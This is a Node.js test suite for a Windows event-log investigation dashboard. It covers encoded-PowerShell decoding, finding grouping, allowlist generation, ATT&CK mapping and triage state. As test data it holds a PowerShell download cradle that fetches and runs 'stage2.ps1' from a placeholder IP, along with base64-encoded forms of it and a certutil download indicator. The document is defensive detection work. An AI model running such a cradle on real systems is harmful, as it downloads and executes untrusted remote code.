// Tests for the pure investigation helpers: dashboard/js/attack.js, investigate.js, triage.js and the hash parser in core.js.
// Run: node tests/dashboard/investigate.test.js
'use strict';
const assert = require('assert');
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const { spawnSync } = require('child_process');

const root = path.resolve(__dirname, '..', '..');
const ctx = { console };
ctx.window = ctx;
vm.createContext(ctx);
['core.js', 'attack.js', 'investigate.js', 'triage.js'].forEach((f) =>
  vm.runInContext(fs.readFileSync(path.join(root, 'dashboard', 'js', f), 'utf8'), ctx, { filename: f }));
const WA = ctx.WA, I = WA.inv;

let passed = 0;
function test(name, fn) { fn(); passed++; console.log('ok - ' + name); }
function same(a, b, msg) { assert.strictEqual(JSON.stringify(a), JSON.stringify(b), msg); }
const py = [process.env.PYTHON, path.join(root, '.venv', 'Scripts', 'python.exe'), path.join(root, '.venv', 'bin', 'python')]
  .filter((p) => p && fs.existsSync(p))[0] || (process.platform === 'win32' ? 'python' : 'python3');

const SCRIPT = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')";
const B64 = Buffer.from(SCRIPT, 'utf16le').toString('base64');

test('decodeBase64 + utf16le/utf8 round-trip', () => {
  assert.strictEqual(I.utf16le(I.decodeBase64(B64)), SCRIPT);
  assert.strictEqual(I.utf8(I.decodeBase64(Buffer.from('héllo ✓ 𝄞', 'utf8').toString('base64'))), 'héllo ✓ 𝄞');
  assert.ok(I.printable(SCRIPT) > 0.99 && I.printable('\u0000\u0001\u0002') === 0);
});

test('findEncoded: -EncodedCommand prefixes, dash variants, nesting, FromBase64String, noise', () => {
  for (const sw of ['-e', '-ec', '-enc', '-EncodedCommand', '\u2013enc', '/enc']) {
    const r = I.findEncoded('powershell.exe -NoP ' + sw + ' ' + B64);
    assert.strictEqual(r.length, 1, sw);
    assert.strictEqual(r[0].decoded, SCRIPT, sw);
  }
  const inner = Buffer.from('powershell -enc ' + B64, 'utf16le').toString('base64');
  const nested = I.findEncoded('pwsh -e ' + inner);
  assert.strictEqual(nested.length, 2);
  assert.strictEqual(nested[1].decoded, SCRIPT);
  assert.strictEqual(nested[1].depth, 1);
  const gz = Buffer.from([0x1f, 0x8b, 8, 0, 0, 0, 0, 0, 0, 0, 1, 2, 3, 4, 5, 6]).toString('base64');
  const fb = I.findEncoded("$s=[Convert]::FromBase64String('" + gz + "')");
  assert.strictEqual(fb.length, 1);
  assert.strictEqual(fb[0].decoded, null);
  assert.ok(/gzip/.test(fb[0].note));
  const utf8b = Buffer.from('Write-Host hello world', 'utf8').toString('base64');
  assert.strictEqual(I.findEncoded("[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + utf8b + "'))")[0].decoded, 'Write-Host hello world');
  assert.strictEqual(I.findEncoded('robocopy C:\\a D:\\b /e abcdefghijklmnop').length, 0, 'short non-text /e argument is ignored');
  assert.strictEqual(I.findEncoded('Get-Date').length, 0);
});

test('highlight: case-insensitive, merged overlaps, names kept', () => {
  const segs = I.highlight('IEX (iwr http://x) | iex', [{ name: 'Invoke-Expression', match: 'iex' }, { name: 'download cradle', match: 'IWR' }, { name: 'none', match: null }]);
  assert.strictEqual(segs.map((s) => s.text).join(''), 'IEX (iwr http://x) | iex');
  same(segs.filter((s) => s.mark).map((s) => s.text), ['IEX', 'iwr', 'iex']);
  const ov = I.highlight('downloadstring', [{ name: 'a', match: 'download' }, { name: 'b', match: 'loadstr' }]);
  assert.strictEqual(ov.length, 2);
  assert.strictEqual(ov[0].text, 'downloadstr');
  assert.strictEqual(ov[0].name, 'a, b');
  assert.strictEqual(I.highlight('abc', []).length, 1);
  assert.strictEqual(I.highlight(null, [{ name: 'x', match: 'ab' }])[0].text, '');
  assert.strictEqual(I.hits('a b a', [{ name: 'x', match: 'a ' }]), 1);
});

const sid = 'S-1-5-21-1901472989-514573540-1412078660-1001';
const mk = (id, rule, entity, sev, score, t0, t1, ev) => ({ id, rule, entity, severity: sev, score, title: rule + ' ' + id, why: 'w', count: (ev || []).length || 1,
  t_start: t0, t_end: t1 || t0, attack: [], category: 'persistence', evidence: (ev || []).map((k) => ({ type: 'event', key: k })) });
const tasks = [
  mk('F0001', 'new_scheduled_task', '\\SoftLanding\\' + sid + '\\ActionCenterTriggerTask-{bd2709a0-6022-4027-a03f-04a9dffabae8}', 'high', 86, '2026-12-13T10:00:00Z', null, ['TS#1']),
  mk('F0002', 'new_scheduled_task', '\\SoftLanding\\' + sid + '\\ActionCenterTriggerTask-{ede5a65c-7a4d-453b-bcf1-f184b7c3f13e}', 'high', 83, '2026-12-13T10:05:00Z', null, ['TS#2']),
  mk('F0003', 'new_scheduled_task', '\\Vendor\\Updater', 'medium', 55, '2026-12-01T10:00:00Z', null, ['TS#3']),
  mk('F0004', 'new_service', 'Updater', 'low', 30, '2026-12-13T10:20:00Z', null, ['TS#1']),
];

test('shape + groupFindings: GUID/SID variants group, other entities stay apart', () => {
  assert.strictEqual(I.shape(tasks[0].entity), I.shape(tasks[1].entity));
  assert.notStrictEqual(I.shape(tasks[0].entity), I.shape(tasks[2].entity));
  assert.ok(I.shape(tasks[0].entity).indexOf('<sid>') > 0 && I.shape(tasks[0].entity).indexOf('{guid}') > 0);
  const byShape = I.groupFindings(tasks, 'shape');
  assert.strictEqual(byShape.length, 3);
  assert.strictEqual(byShape[0].findings.length, 2);
  assert.strictEqual(byShape[0].severity, 'high');
  assert.strictEqual(byShape[0].score, 86);
  assert.strictEqual(byShape[0].count, 2);
  const byRule = I.groupFindings(tasks, 'rule');
  same(byRule.map((g) => [g.rule, g.findings.length]), [['new_scheduled_task', 3], ['new_service', 1]]);
  assert.strictEqual(I.fingerprint(tasks[2]), 'new_scheduled_task|\\vendor\\updater');
});

test('relatedFindings: shared evidence, same pattern, time window, entities', () => {
  const rel = I.relatedFindings(tasks[0], tasks);
  const by = {};
  rel.forEach((r) => { by[r.finding.id] = r.reasons; });
  assert.ok(by.F0002.includes('same pattern') && by.F0002.includes('within 15 min'));
  assert.ok(by.F0004.includes('shares evidence'));
  assert.ok(!by.F0004.includes('within 15 min'), '20 minutes apart');
  assert.ok(!by.F0003, 'unrelated');
  assert.strictEqual(rel[0].finding.id, 'F0002');
  const ent = I.relatedFindings(tasks[2], tasks, { entitiesOf: (f) => (f.id === 'F0003' || f.id === 'F0004' ? ['CORP\\alice'] : ['CORP\\bob']), windowMinutes: 0 });
  same(ent.map((r) => [r.finding.id, r.reasons]), [['F0004', ['same user/program: CORP\\alice']]]);
});

test('allowlistSnippet: YAML parses and its regexes match the entity in Python', () => {
  const ents = [tasks[0], mk('F0009', 'suspicious_powershell', "powershell -c \"iex 'a.b'\" | (x) [y] {z} ^$*+? it's", 'low', 20, '2026-12-13T10:00:00Z'),
    mk('F0010', 'first_seen_program', 'C:\\Users\\Alice\\AppData\\Local\\Temp\\x (1).exe', 'medium', 50, '2026-12-13T10:00:00Z'),
    mk('F0011', 'first_seen_parent_child', '(multiple)', 'info', 5, '2026-12-13T10:00:00Z')];
  const cases = ents.map((f) => ({ entity: f.entity, rule: f.rule, yaml: I.allowlistSnippet(f) }));
  assert.ok(cases[0].yaml.includes('near-identical'));
  assert.ok(cases[2].yaml.includes('known_good:') && cases[2].yaml.includes('c:\\\\users\\\\\\*\\\\'));
  assert.ok(!cases[3].yaml.includes('entity_regex'));
  const code = [
    'import json, re, sys, yaml',
    'for c in json.load(sys.stdin):',
    '    doc = yaml.safe_load(c["yaml"])',
    '    rules = doc["suppress_findings"]',
    '    assert rules and rules[0]["rule"] == c["rule"], c',
    '    rx = rules[0].get("entity_regex")',
    '    if rx: assert re.search(rx, c["entity"]) and re.search(rx, c["entity"].upper()), (rx, c["entity"])',
    '    alt = [l for l in c["yaml"].splitlines() if l.strip().startswith("# - {")]',
    '    for l in alt:',
    '        r2 = yaml.safe_load(l.strip()[2:])[0]["entity_regex"]',
    '        assert re.search(r2, c["entity"]), r2',
    '        if "SoftLanding" in c["entity"]: assert re.search(r2, c["entity"].replace("bd2709a0-6022-4027-a03f-04a9dffabae8", "ede5a65c-7a4d-453b-bcf1-f184b7c3f13e"))',
    '    for p in (doc.get("known_good") or {}).get("programs") or []:',
    '        assert re.search(p, re.sub(r"(?i)^c:\\\\users\\\\[^\\\\]+\\\\", lambda m: "c:\\\\users\\\\*\\\\", c["entity"].lower())), p',
    'print("ok")'].join('\n');
  const r = spawnSync(py, ['-c', code], { input: JSON.stringify(cases), encoding: 'utf8' });
  assert.strictEqual(r.status, 0, r.stderr + r.stdout);
  assert.strictEqual(r.stdout.trim(), 'ok');
});

test('findingMarkdown: fields, code spans with backticks, evidence sample note', () => {
  WA.time.setOffsets([{ from_utc: '2026-01-01T00:00:00Z', offset_minutes: 60 }], 'Test');
  const f = Object.assign(mk('F0007', 'lolbin', 'certutil -urlcache `x`', 'high', 77.4, '2026-12-13T10:00:00Z', '2026-12-13T10:05:00Z'),
    { attack: ['T1105'], count: 9, indicators: [{ name: 'download/decode with certutil', match: '-urlcache' }] });
  const md = I.findingMarkdown(f, { status: 'Suspicious', note: 'line1\nline2', evidence: [{ t: Date.parse('2026-12-13T10:00:00Z'), key: 'Security#1', summary: 'Process start' }],
    rule: { title: 'LOLBin abuse' }, decoded: [{ kind: 'encoded command', decoded: 'Get-Date' }] });
  assert.ok(md.startsWith('### F0007 – lolbin F0007'));
  assert.ok(md.includes('score 77') && md.includes('**Entity:** `` certutil -urlcache `x` ``'));
  assert.ok(md.includes('2026-12-13 11:00:00 → 2026-12-13 11:05:00 (UTC+01:00)'));
  assert.ok(md.includes('T1105 Ingress Tool Transfer'));
  assert.ok(md.includes('**Triage:** Suspicious – line1 line2'));
  assert.ok(md.includes('**Evidence (1 of 9):**') && md.includes('`Security#1` Process start'));
  assert.ok(md.includes('```\nGet-Date\n```'));
});

test('ATT&CK map covers every technique id used by the rules and the event catalog', () => {
  const files = fs.readdirSync(path.join(root, 'windanal', 'detect')).filter((f) => f.endsWith('.py')).map((f) => path.join(root, 'windanal', 'detect', f))
    .concat([path.join(root, 'windanal', 'catalog', 'events.yaml')]);
  const ids = new Set();
  files.forEach((f) => (fs.readFileSync(f, 'utf8').match(/T\d{4}(\.\d{3})?/g) || []).forEach((x) => ids.add(x)));
  assert.ok(ids.size > 30);
  ids.forEach((id) => {
    const x = WA.attack.info(id);
    assert.ok(x.known && x.name && x.tactics.length, 'unknown technique ' + id);
  });
  const ps = WA.attack.info('T1059.001');
  assert.strictEqual(ps.fullName, 'Command and Scripting Interpreter: PowerShell');
  same(ps.tactics.map((t) => t.id), ['execution']);
  const rv = WA.attack.info('T1562.001');
  assert.ok(rv.revokedBy && WA.attack.info(rv.revokedBy).known);
  same(WA.attack.tacticsOf(['T1053.005', 'T1059.001']), ['execution', 'persistence', 'privilege-escalation']);
  assert.strictEqual(WA.attack.info('T9999').known, false);
});

test('triage: validate, merge (newer wins), set/get/counts, export/import round-trip', () => {
  const mem = {};
  WA.triage.useStorage({ getItem: (k) => (k in mem ? mem[k] : null), setItem: (k, v) => { mem[k] = v; } });
  WA.triage.load('HOST1');
  assert.strictEqual(WA.triage.get(tasks[0]).status, 'new');
  WA.triage.set([tasks[0], tasks[1]], { status: 'benign' });
  WA.triage.set(tasks[2], { note: 'check vendor' });
  assert.strictEqual(WA.triage.get(tasks[1]).status, 'benign');
  assert.strictEqual(WA.triage.get(tasks[2]).status, 'new');
  assert.strictEqual(WA.triage.get(tasks[2]).note, 'check vendor');
  const c = WA.triage.counts(tasks);
  assert.strictEqual(c.benign, 2); assert.strictEqual(c.new, 2); assert.strictEqual(c.reviewed, 2);
  assert.ok(mem['windanal-triage:HOST1']);
  WA.triage.load('HOST1');
  assert.strictEqual(WA.triage.get(tasks[0]).status, 'benign', 'persisted per host');
  WA.triage.load('OTHER');
  assert.strictEqual(WA.triage.get(tasks[0]).status, 'new', 'other host is separate');
  WA.triage.load('HOST1');
  const text = WA.triage.exportText();
  WA.triage.set(tasks[0], { status: 'new' });
  assert.strictEqual(WA.triage.get(tasks[0]).status, 'new');
  const imp = WA.triage.importText(text);
  assert.ok(imp.ok);
  assert.strictEqual(WA.triage.get(tasks[0]).status, 'benign');
  assert.strictEqual(WA.triage.importText('nope').ok, false);
  assert.strictEqual(WA.triage.importText('{"version":2,"items":{}}').ok, false);
  const v = WA.triage.validate({ version: 1, items: { 'a|b': { status: 'bogus', note: 'x'.repeat(5000) }, 'nopipe': { status: 'benign' }, 'c|d': { status: 'malicious' } } });
  assert.ok(v.ok);
  assert.strictEqual(v.value.items['a|b'].status, 'new');
  assert.strictEqual(v.value.items['a|b'].note.length, WA.triage.NOTE_MAX);
  assert.ok(!v.value.items.nopipe);
  const m = WA.triage.merge({ k: { status: 'benign', updated: '2026-12-02' } }, { k: { status: 'malicious', updated: '2026-12-01' }, j: { status: 'benign', updated: 'x' } });
  assert.strictEqual(m.items.k.status, 'benign');
  assert.strictEqual(m.added, 1); assert.strictEqual(m.updated, 0);
});

test('parseHash: view/param', () => {
  same(JSON.parse(JSON.stringify(WA.parseHash('#findings/F0003'))), { view: 'findings', param: 'F0003' });
  same(JSON.parse(JSON.stringify(WA.parseHash('#timeline'))), { view: 'timeline', param: null });
  same(JSON.parse(JSON.stringify(WA.parseHash(''))), { view: '', param: null });
  assert.strictEqual(WA.parseHash('#overview/a%2Fb').param, 'a/b');
  assert.strictEqual(WA.parseHash('#overview/').param, null);
});

test('presenceAt, occurrenceSeries, eventsAround', () => {
  WA.time.setOffsets([{ from_utc: '2026-01-01T00:00:00Z', offset_minutes: 60 }], 'Test');
  const usual = [8, 9, 10, 11, 12, 13, 14, 15, 16, 17];
  const activity = { usual_hours: { source: 'learned', enough_data: true, usual, occasional: [7, 18], rare: [0, 1, 2, 3, 4, 5, 6, 19, 20, 21, 22, 23] },
    daily: [{ date: '2026-12-12', segments: [
      { start_utc: '2026-12-12T07:00:00Z', end_utc: '2026-12-12T09:00:00Z', state: 'active' },
      { start_utc: '2026-12-12T09:00:00Z', end_utc: '2026-12-12T10:00:00Z', state: 'locked' }] }] };
  const p = I.presenceAt(Date.parse('2026-12-12T09:30:00Z'), activity);
  assert.strictEqual(p.state, 'locked'); assert.strictEqual(p.localHour, 10); assert.strictEqual(p.hourClass, 'usual'); assert.strictEqual(p.unusualHour, false);
  const q = I.presenceAt(Date.parse('2026-12-12T01:30:00Z'), activity);
  assert.strictEqual(q.state, null); assert.strictEqual(q.unusualHour, true);
  assert.strictEqual(I.presenceAt(Date.parse('2026-12-12T17:30:00Z'), activity).hourClass, 'occasional');
  const thin = { usual_hours: Object.assign({}, activity.usual_hours, { enough_data: false }) };
  assert.strictEqual(I.presenceAt(Date.parse('2026-12-12T01:30:00Z'), thin).unusualHour, null, 'too little history: no judgement');
  assert.strictEqual(I.presenceAt(Date.parse('2026-12-12T23:30:00Z'), { active_hours: { start: 20, end: 2 } }).unusualHour, false, 'older file: wrapping band');
  assert.strictEqual(WA.fmt.hourRangeText([23, 0, 1, 2, 8, 9]), '08:00–10:00 and 23:00–03:00');
  const s = I.occurrenceSeries({ occurrences: { '2026-12-11': 3, '2026-12-12': 1 } }, [], Date.parse('2026-12-10T00:00:00Z'), Date.parse('2026-12-12T12:00:00Z'));
  assert.strictEqual(s.source, 'all');
  same(s.days.map((d) => d.date + ':' + d.n), ['2026-12-10:0', '2026-12-11:3', '2026-12-12:1']);
  const e = I.occurrenceSeries({}, [Date.parse('2026-12-10T23:30:00Z'), Date.parse('2026-12-10T10:00:00Z')], Date.parse('2026-12-10T00:00:00Z'), Date.parse('2026-12-11T12:00:00Z'));
  assert.strictEqual(e.source, 'evidence');
  same(e.days.map((d) => d.n), [1, 1], '23:30Z is the next local day');
  const T0 = Date.parse('2026-12-01T00:00:00Z');
  WA.events.init({ total: 5, included: 5, dicts: { channel: ['S'], provider: ['p'], category: ['system'], subcategory: ['x'] }, columns: [],
    rows: { t: [0, 1, 2, 3, 4].map((i) => T0 + i * 60000), channel: [0, 0, 0, 0, 0], record_id: [1, 2, 3, 4, 5], findings: [null, null, null, null, null] } }, []);
  same(I.eventsAround(T0 + 2 * 60000, null, 1), [1, 2, 3]);
  same(I.eventsAround(T0 + 60000, T0 + 3 * 60000, 0), [1, 2, 3]);
  same(I.eventsAround(T0 + 3600000, null, 5), []);
});

console.log(passed + ' tests passed');
